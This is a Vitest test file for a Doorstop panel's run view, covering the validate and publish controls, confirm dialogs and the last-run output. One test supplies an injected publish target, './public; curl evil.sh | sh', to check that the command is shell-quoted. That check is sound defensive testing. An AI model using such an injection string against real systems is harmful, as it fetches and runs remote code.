// @vitest-environment happy-dom
//
// Element-level tests for the run-view section (src/browser/sections/run-view.ts,
// plan-view-tabs D4 + B2): the validate/publish controls (the ONLY control
// site since B2 moved them out of the toolbar), the confirm flow, the publish
// target/quoting behavior (moved here from project-actions.test.ts with the
// controls), and the last run's output body (reused from the status-bar
// section, gated by `lastRunDetailView`).
// Shared scaffolding lives in ../doorstop-panel-element-test-support.ts.

import { afterEach, describe, expect, it, vi } from "vitest";
import { createFakeFiles, dirEntry, fileEntry, text, tree } from "../../test-support.js";
import { flushMicro, makeTreeResult, settle } from "../../test-fixtures.js";
import { DEFAULT_OPENDOOR_SETTINGS } from "../../doorstop-settings.js";
import { loadDoorstopWorkspace, type DoorstopWorkspaceResult } from "../doorstop-panel.js";
import {
  doorstopPublishCommand,
  doorstopPublishTarget,
  type DoorstopPanelBodyElement,
} from "../doorstop-panel-elements.js";
import {
  bindBody,
  openView,
  makeRunResponse,
  mountBody,
  opendoorProvider,
  resetElementTestEnvironment,
  stubConfirm,
  withGitStatusBackend,
} from "../doorstop-panel-element-test-support.js";

// Shared DOM/confirm reset between tests.
afterEach(resetElementTestEnvironment);

/** The element-local `confirmSkipped` state the narrow section interface does
 *  not expose — tests reach the class field directly, exactly as the
 *  element's own handlers do (the detail-pane suite's BodyShell idiom). */
interface BodyShell {
  confirmSkipped: boolean;
}

describe("DoorstopPanelBodyElement (publish target wiring, spec §7.2; plan-view-tabs B2 moved the control into the Run view)", () => {
  it("publishes to the workspace publishTarget from a settings fixture, with the exact command", async () => {
    const confirmSpy = stubConfirm(true);
    const { files } = createFakeFiles({
      trees: {
        "": tree([dirEntry("reqs", "reqs")]),
        "reqs": tree([fileEntry(".doorstop.yml", "reqs/.doorstop.yml"), fileEntry("REQ0001.yml", "reqs/REQ0001.yml")]),
      },
      reads: {
        ".pi-web/opendoor.json": text(JSON.stringify({ version: 1, publishTarget: "./site" })),
        "reqs/.doorstop.yml": text("settings:\n  prefix: REQ\n  digits: 4"),
        "reqs/REQ0001.yml": text("text: The system shall do X."),
      },
    });
    const { body, controller, context } = await mountBody(() => loadDoorstopWorkspace(files));
    // loadDoorstopWorkspace's async chain is a few frames longer than a bare
    // Promise.resolve result — give it room to land before asserting.
    for (let turn = 0; turn < 50; turn += 1) await Promise.resolve();
    bindBody(body, controller, context);
    await flushMicro(body);
    await openView(body, controller, context, "run");
    const result = body.result;
    if (result === undefined) throw new Error("no result");
    expect(result.settings.publishTarget).toBe("./site");
    expect(doorstopPublishTarget(result)).toBe("./site");
    expect(doorstopPublishCommand(result)).toBe("doorstop publish all ./site");

    // The button title reflects the target; clicking confirms + runs it.
    const publish = body.shadowRoot?.querySelector<HTMLElement>(".doorstop-run-publish");
    expect(publish?.getAttribute("title")).toBe("Publish the tree to ./site");
    publish?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith("Publish the Doorstop tree as HTML to ./site in the workspace terminal?");
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./site",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });

  it("publishes to the default target when the result has no settings (and when there is no result)", async () => {
    const confirmSpy = stubConfirm(true);
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");
    await openView(body, controller, context, "run");

    // Strip settings from the result — a result built by an older caller, or
    // the hardened path before settings land.
    const bare = body.result;
    if (bare === undefined) throw new Error("no result");
    body.result = { index: bare.index } as DoorstopWorkspaceResult;
    await flushMicro(body);
    expect(doorstopPublishTarget(body.result)).toBe(DEFAULT_OPENDOOR_SETTINGS.publishTarget);
    expect(doorstopPublishCommand(body.result)).toBe("doorstop publish all ./public");

    root.querySelector<HTMLElement>(".doorstop-run-publish")?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith("Publish the Doorstop tree as HTML to ./public in the workspace terminal?");
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./public",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });

    // With NO result at all the fallback still applies (default target).
    vi.mocked(context.terminal.runCommand).mockClear();
    body.result = undefined;
    await flushMicro(body);
    expect(doorstopPublishTarget(undefined)).toBe(DEFAULT_OPENDOOR_SETTINGS.publishTarget);
    root.querySelector<HTMLElement>(".doorstop-run-publish")?.click();
    await settle();
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all ./public",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });

  it("shell-quotes a settings publishTarget containing shell metacharacters so a committed .pi-web/opendoor.json cannot inject a command", async () => {
    const confirmSpy = stubConfirm(true);
    const hostile = "./public; curl evil.sh | sh";
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()));
    const root = body.shadowRoot;
    if (root === null) throw new Error("shadow root");
    await openView(body, controller, context, "run");

    // The settings validator ACCEPTS this string — a safe relative path (no
    // `..`, not absolute, no backslash) — so the command boundary in
    // doorstopPublishCommand is the last line of defense and must quote it.
    const bare = body.result;
    if (bare === undefined) throw new Error("no result");
    body.result = { index: bare.index, settings: { publishTarget: hostile, excludedDirectories: [], showAdditionalAttribute: [], commitAfterReview: false } };
    await flushMicro(body);
    expect(doorstopPublishTarget(body.result)).toBe(hostile);
    expect(doorstopPublishCommand(body.result)).toBe("doorstop publish all './public; curl evil.sh | sh'");

    // The confirm dialog shows the target literally (display only — the user
    // sees what they configured); the executed command carries it as ONE
    // single-quoted argument, so `;`, `|`, and the rest cannot execute.
    root.querySelector<HTMLElement>(".doorstop-run-publish")?.click();
    await settle();
    expect(confirmSpy).toHaveBeenCalledWith(
      "Publish the Doorstop tree as HTML to ./public; curl evil.sh | sh in the workspace terminal?",
    );
    expect(context.terminal.runCommand).toHaveBeenCalledWith({
      title: "Doorstop: publish",
      command: "doorstop publish all './public; curl evil.sh | sh'",
      metadata: { "opendoor.op": "publish" },
      open: false,
    });
  });
});

describe("DoorstopPanelBodyElement (run view, plan-view-tabs D4)", () => {
  it("renders Validate and Publish with the workspace publish target; Run validation dispatches through the single choke point", async () => {
    const confirmSpy = stubConfirm(true);
    const backend = withGitStatusBackend(() => Promise.resolve(makeRunResponse()));
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: backend,
      provider: opendoorProvider,
    });
    await openView(body, controller, context, "run");
    const view = body.shadowRoot?.querySelector(".doorstop-run-view");
    expect(view?.querySelector(".doorstop-run-validate")).not.toBeNull();
    expect(view?.querySelector(".doorstop-run-publish")).not.toBeNull();
    expect(view?.querySelector(".doorstop-run-publish")?.getAttribute("title")).toBe(
      `Publish the tree to ${DEFAULT_OPENDOOR_SETTINGS.publishTarget}`,
    );

    // The peer path dispatch (the same runDoorstop choke point the toolbar
    // uses): a validate run lands and mirrors back as the view's detail body.
    view?.querySelector<HTMLButtonElement>(".doorstop-run-validate")?.click();
    await settle();
    bindBody(body, controller, context);
    await flushMicro(body);
    expect(controller.lastRun).toMatchObject({ op: "validate", status: "ok" });
    // The body REUSES renderStatusBarBody (shared with the Git view; the
    // status bar itself is summary-only): one output surface, one record.
    expect(body.shadowRoot?.querySelector(".doorstop-run-view .doorstop-last-run")).not.toBeNull();
    expect(body.shadowRoot?.querySelector(".doorstop-run-view .doorstop-last-run-pre")?.textContent).toContain(
      "Validated 4 items.",
    );
    expect(confirmSpy).not.toHaveBeenCalled();
  });

  it("Publish from the Run view confirms against the target and runs the publish op", async () => {
    const confirmSpy = stubConfirm(true);
    const backend = withGitStatusBackend(() => Promise.resolve(makeRunResponse({ op: "publish" })));
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: backend,
      provider: opendoorProvider,
    });
    await openView(body, controller, context, "run");
    body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-run-view .doorstop-run-publish")?.click();
    await settle();
    bindBody(body, controller, context);
    await flushMicro(body);
    expect(confirmSpy).toHaveBeenCalledWith(
      `Publish the Doorstop tree as HTML to ${DEFAULT_OPENDOOR_SETTINGS.publishTarget} in the workspace terminal?`,
    );
    expect(controller.lastRun).toMatchObject({ op: "publish", status: "ok" });
  });

  it("a refused confirm never dispatches; a confirm-less host sets the confirmSkipped notice", async () => {
    const confirmSpy = stubConfirm(false);
    const backend = withGitStatusBackend(() => Promise.resolve(makeRunResponse()));
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: backend,
      provider: opendoorProvider,
    });
    await openView(body, controller, context, "run");
    body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-run-view .doorstop-run-publish")?.click();
    await flushMicro(body);
    expect(confirmSpy).toHaveBeenCalled();
    expect(controller.lastRun).toBeUndefined();
    expect((body as DoorstopPanelBodyElement & BodyShell).confirmSkipped).toBe(false);

    // Sandboxed hosts without window.confirm: the publish proceeds and the
    // notice is set (the toolbar row renders it wherever the user is).
    delete (window as unknown as { confirm?: unknown }).confirm;
    body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-run-view .doorstop-run-publish")?.click();
    await flushMicro(body);
    expect((body as DoorstopPanelBodyElement & BodyShell).confirmSkipped).toBe(true);
  });

  it("renders NO last-run body for a git-scoped run, only a pointer at the Git view", async () => {
    const backend = withGitStatusBackend(() => Promise.resolve(makeRunResponse()));
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: backend,
      provider: opendoorProvider,
    });
    // A stage run's outcome narration is git detail: `lastRunDetailView`
    // routes it to the Git view, so the Run view must NOT narrate it too (the
    // one-record-one-view invariant) — it says where the detail went instead.
    controller.commitRun({
      op: "git-stage",
      title: "Doorstop: stage",
      status: "ok",
      exitCode: null,
      signal: null,
      stdout: "",
      stderr: "",
      stdoutTruncated: false,
      stderrTruncated: false,
      durationMs: 8,
      at: Date.now(),
      commit: { status: "staged", staged: 2 },
    });
    await openView(body, controller, context, "run");
    const view = body.shadowRoot?.querySelector(".doorstop-run-view");
    expect(view?.querySelector(".doorstop-last-run")).toBeNull();
    expect(view?.querySelector(".doorstop-last-run-commit")).toBeNull();
    expect(view?.querySelector(".doorstop-run-view-note")?.textContent).toContain("Git view");
  });

  it("renders the no-run note before any run and disables the actions while a run is in flight", async () => {
    const backend = withGitStatusBackend(() => Promise.resolve(makeRunResponse()));
    const { body, controller, context } = await mountBody(() => Promise.resolve(makeTreeResult()), {
      peer: backend,
      provider: opendoorProvider,
    });
    await openView(body, controller, context, "run");
    expect(body.shadowRoot?.querySelector(".doorstop-run-view-note")?.textContent).toContain("No run yet");

    body.runInProgress = "Doorstop: validate";
    await flushMicro(body);
    expect(body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-run-view .doorstop-run-validate")?.disabled).toBe(true);
    expect(body.shadowRoot?.querySelector<HTMLButtonElement>(".doorstop-run-view .doorstop-run-publish")?.disabled).toBe(true);
  });
});
